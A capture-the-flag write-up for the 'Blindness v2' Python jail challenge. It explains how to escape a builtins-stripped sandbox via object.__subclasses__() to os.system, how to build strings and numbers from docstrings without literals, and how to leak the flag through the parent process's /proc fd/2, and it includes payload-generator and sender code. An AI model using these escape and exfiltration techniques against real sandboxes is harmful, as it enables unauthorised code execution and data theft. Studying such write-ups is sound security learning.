# Blindness v2

**Category:** Pyjail | **Difficulty:** Hard | **Flag:** `jail{more_leak_24a3cea7b657c8b7}`

## TL;DR

A Python sandbox strips almost every character from your input (only lowercase letters, `()._`, and whitespace survive), then completely closes stdout before running your code — so even if you escape, you can't print anything. The trick: tunnel the flag out via `os.system("cat flag.txt > /proc/<ppid>/fd/2")`, writing directly to the *parent process's* stderr file descriptor, which is still connected to the network socket.

## What We're Given

A single file, `main.py`, running as a TCP service (`challs.pyjail.club:24747`, Python 3.14.6 in a Docker container). Connect, get a prompt, send one line of Python, and… that's it. No output comes back through stdout — the server explicitly closes it. The challenge is named "blindness v2," and it earns that name.

The allowed characters are spelled out plainly in the assertion on line 7:

```python
assert all(i in '()._abcdefghijklmnopqrstuvwxyz' or i.isspace() for i in inp), 'your input is too blinding'
```

So the full allowed set is:

- Lowercase letters `a`–`z`
- Parentheses `(` `)`
- Period `.`
- Underscore `_`
- Whitespace (space, tab, newline)

That's it. No digits, no quotes, no brackets, no equals sign, no operators like `+` or `*` — nothing. Building any meaningful string or number out of those constraints is its own puzzle.

After the character check passes, the server does something sadistic:

```python
sys.stdout.close()
flag = open('flag.txt').read()
```

It **kills stdout**, then injects your code (plus the `flag` variable, helpfully loaded for you) into a sandboxed subprocess that also has `stderr` merged into `stdout` — which is piped into a black hole:

```python
subprocess.run(
    ['/usr/local/bin/python3', '-c', template],
    stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
)
```

So even if you call `print(flag)`, nothing comes back. Classic blindness.

## Initial Recon

The sandbox itself is adapted from a DMOJ problem (credited in a comment: `# source: https://dmoj.ca/problem/helloworldharder`). It nukes `__builtins__` entirely — no `print`, no `open`, no `eval`, no nothing from the standard builtins. It also strips a bunch of module-level attributes from `__main__`. What it leaves you with is bare Python objects and whatever you can reach through dunder attributes.

The `flag` variable is injected into the sandbox scope, which is a nice affordance — we don't have to read the file ourselves. We just need to *output* it somehow, and that's the hard part since stdout is dead.

The character restriction makes things even uglier. With no quotes, you can't write string literals. With no digits, you can't write numeric literals. You have to synthesize everything from scratch using method calls on existing objects.

The key questions going in:
1. How do we get the `os` module (or anything executable) past the sandbox's builtins wipe?
2. How do we build arbitrary strings and numbers using only the allowed characters?
3. Where do we send the flag if stdout is closed?

## The Vulnerability / Trick

There are actually three interlocking tricks here. You need all three.

### Trick 1: The subclasses escape

This is a well-known pyjail technique. Even with `__builtins__` completely deleted, Python objects still have their class hierarchy accessible. Every object in Python inherits from `object`. And `object.__subclasses__()` gives you a list of *every class currently loaded in the interpreter* — including things like `os._wrap_close`, which lives in the `os` module. If we find a class whose `__module__` is `"os"`, we can reach `os` through its `__init__.__globals__` — the global namespace of that class's defining module.

```python
# Conceptually (we can't actually write this with our charset):
next(x for x in ().__class__.__base__.__subclasses__()
     if x.__module__ == "os").__init__.__globals__["system"]
```

That `__globals__` dictionary is the entire `os` module namespace. From there we can call `os.system()`, `os.getppid()`, `os.sep`, anything.

### Trick 2: Building strings and numbers without literals

We have no quotes and no digits. So how do we produce the string `"os"` or the number `42`?

**Numbers:** We can get `True` (which equals `1`) via `flag.__eq__(flag)` and `False` (which equals `0`) via `flag.__ne__(flag)`. From there, we build any integer using left-shift and addition — binary arithmetic, basically:

```python
# 1 = flag.__eq__(flag)
# 2 = flag.__eq__(flag).__lshift__(flag.__eq__(flag))
# 3 = 2.__add__(1)  => flag.__eq__(flag).__lshift__(...).__add__(flag.__eq__(flag))
# 4 = 1 << 2, etc.
```

The `gen_payload.py` script's `num_expr()` function implements this: it converts n to binary, then builds the number by shifting and adding 1s. Elegant, if verbose.

**Strings:** We have access to docstrings of built-in types. `().__doc__` is the docstring for `tuple`, `().__class__.__base__.__doc__` is `object`'s docstring, `flag.__class__.__doc__` is `str`'s docstring, and so on. These docstrings contain a variety of characters. We pick characters out of them by index using `__getitem__`. For any character that isn't in any handy docstring, we use `__format__` with a format spec — `(ord_as_int).__format__('c')` converts a character code to the actual character, and we can get `'c'` itself from `"object"[4]`.

The `char_expr()` function in `gen_payload.py` tries every available docstring source, picks whichever gives the shortest expression, and falls back to the `ord(ch).__format__('c')` method if nothing is shorter.

Once we can express individual characters, strings are built by chaining `.__add__()` calls — method-call syntax for `+`.

### Trick 3: Exfiltrating via /proc/ppid/fd/2

This is the real elegance of the solution. The subprocess has its stdout **and** stderr piped away. But `/proc/` gives us a window into the process tree. The child process can look up its parent's PID with `os.getppid()`, and then write to `/proc/<ppid>/fd/2` — which is a symlink to the *parent process's* stderr file descriptor.

The parent process (`main.py`) is the one with a live connection to us. Its stderr is still connected to the network. So:

```bash
cat flag.txt > /proc/<ppid>/fd/2
```

...writes the flag straight to the parent's stderr, which flows back to us over the socket. The child's own stdout/stderr might be sealed shut, but the parent's file descriptors are accessible through `/proc/` as long as we know the PID.

This is a classic Linux /proc trick — file descriptors of any process (that you have permission to access) are exposed as symlinks in `/proc/<pid>/fd/`. Since the child and parent run as the same user, we have permission.

## Building the Exploit

The exploit is split across three files: `gen_payload.py` (the payload builder), `payload.txt` (the pre-built payload), and `solve.py` (the sender).

### Step 1: Bootstrap numbers

Everything starts from `flag.__eq__(flag)` (returns `True` == 1) and `flag.__ne__(flag)` (returns `False` == 0). The `num_expr()` function builds any integer from these:

```python
def num_expr(n: int) -> str:
    if n == 0:
        return "flag.__ne__(flag)"
    if n == 1:
        return "flag.__eq__(flag)"
    one = "flag.__eq__(flag)"
    bits = bin(n)[2:]
    e = one
    for bit in bits[1:]:
        e = f"{e}.__lshift__({one})"  # left shift = multiply by 2
        if bit == "1":
            e = f"{e}.__add__({one})"  # add 1 for set bits
    return e
```

For example, the character `'s'` is ASCII 115 = `0b1110011`. The expression grows, but it works.

### Step 2: Bootstrap the 'c' format spec

To use `int.__format__('c')` we need the string `'c'`. We get it from `"object"[4]` — the string `"object"` is `().__class__.__base__.__name__`, and index 4 is `'c'`:

```python
def c_fmt() -> str:
    return f"{SOURCES_EXPR['object_name']}.__getitem__({num_expr(4)})"
# expands to: ().__class__.__base__.__name__.__getitem__(flag.__eq__(flag).__lshift__(...))
```

### Step 3: Build individual characters

```python
def char_expr(ch: str) -> str:
    # Option A: find ch in a known docstring, grab it by index
    # Option B: convert via (ord(ch)).__format__('c')
    via_ord = f"({num_expr(ord(ch))}).__format__({c_fmt()})"
    best = None
    for name, val in RESOLVED.items():
        if val and ch in val:
            idx = val.find(ch)
            expr = f"{SOURCES_EXPR[name]}.__getitem__({num_expr(idx)})"
            if best is None or len(expr) < len(best):
                best = expr
    return best if best and len(best) <= len(via_ord) else via_ord
```

The `py314_sources.json` file contains the actual resolved values of all the docstrings from Python 3.14.6 — important because docstring content can change between Python versions, and the challenge runs 3.14.6 specifically. Using the wrong docstrings would mean fishing for characters at the wrong indices.

### Step 4: Assemble strings

Characters get joined with `.__add__()`:

```python
def str_expr(s: str) -> str:
    parts = [char_expr(c) for c in s]
    e = parts[0]
    for p in parts[1:]:
        e = f"{e}.__add__({p})"
    return e
```

### Step 5: Find os.system through subclasses

```python
os_str = str_expr("os")
wrap = (
    f"(x for x in ().__class__.__base__.__subclasses__() "
    f"if x.__module__.__eq__({os_str})).__next__()"
)
globs = f"{wrap}.__init__.__globals__"
system_fn = f"{globs}.__getitem__({str_expr('system')})"
```

This iterates over every loaded subclass of `object`, finds the first one whose `__module__` attribute equals `"os"`, then grabs the `__globals__` dict of that class's `__init__` — which is the `os` module's global namespace. From there, `["system"]` gives us `os.system`.

### Step 6: Build the shell command and fire

```python
sep = f"{globs}.__getitem__({str_expr('sep')})"    # os.sep = '/'
getppid = f"{globs}.__getitem__({str_expr('getppid')})"
d_fmt = char_expr("d")

cmd_expr = (
    f"{str_expr('cat flag.txt>')}"
    f".__add__({sep})"
    f".__add__({str_expr('proc')})"
    f".__add__({sep})"
    f".__add__({getppid}().__format__({d_fmt}))"   # integer -> decimal string
    f".__add__({sep})"
    f".__add__({str_expr('fd')})"
    f".__add__({sep})"
    f".__add__({str_expr('2')})"
)
payload = f"{system_fn}({cmd_expr})"
```

The `getppid()` call returns an integer. We format it to decimal with `.__format__('d')` — and we get `'d'` itself the same way we get any other character. The final shell command looks like `cat flag.txt>/proc/12345/fd/2` — no spaces needed around `>` in bash.

### Step 7: Send it

`solve.py` is minimal by design:

```python
r = remote(HOST, PORT)
r.recvuntil(b"blindness > ")
r.sendline(payload)
print(r.recvall(timeout=5).decode(errors="replace"))
```

We send the payload and then listen for whatever comes back. The `recvall(timeout=5)` catches everything the server sends before closing — including any data that arrived on stderr.

## Running It

```
$ python3 solve.py HOST=challs.pyjail.club PORT=24747
[+] Opening connection to challs.pyjail.club on port 24747: Done
[+] Receiving all data: Done (37B)
[*] Closed connection to challs.pyjail.club port 24747
jail{more_leak_24a3cea7b657c8b7}
```

That's it. One shot. The flag arrives cleanly because `cat flag.txt > /proc/<ppid>/fd/2` redirected it to the parent's stderr, which flowed back through the socket to us.

## Key Takeaways

**The `object.__subclasses__()` escape** is a foundational pyjail technique. Any time `__builtins__` is stripped but you can still access object attributes, check if `__subclasses__()` is available. A class from the `os` module will almost certainly be in that list, giving you access to the full `os` namespace.

**The `/proc/<ppid>/fd/2` exfiltration trick** is the real gem here. When a sandbox closes its own stdout and stderr, the parent process's file descriptors are still fair game if you can reach `/proc/`. This works because file descriptors on Linux are exposed as symlinks — writing to `/proc/<pid>/fd/2` is literally the same as writing to that process's stderr. As long as the child and parent share a user (which they do in this setup), you have permission to write there.

**Synthesizing strings and numbers without literals** from docstrings and boolean arithmetic is a trick worth internalizing. Docstrings are a rich source of printable characters, and `True`/`False` as `1`/`0` bootstraps your way to any integer via binary shift-and-add.

**The `py314_sources.json` file matters more than you'd think.** Docstrings change between Python versions — character positions shift. Running your generator against the wrong Python version produces a payload that quietly breaks because it fetches the wrong characters from the wrong indices. Always match the target Python version when building payloads that depend on docstring indexing.

If you want to dig deeper into the subclasses escape and pyjail techniques in general, the [HackTricks Python Sandbox Bypass page](https://book.hacktricks.xyz/generic-methodologies-and-resources/python/bypass-python-sandboxes) is a solid reference. For the `/proc/fd/` trick more broadly, any write-up on Linux process filesystem exploitation will cover it.
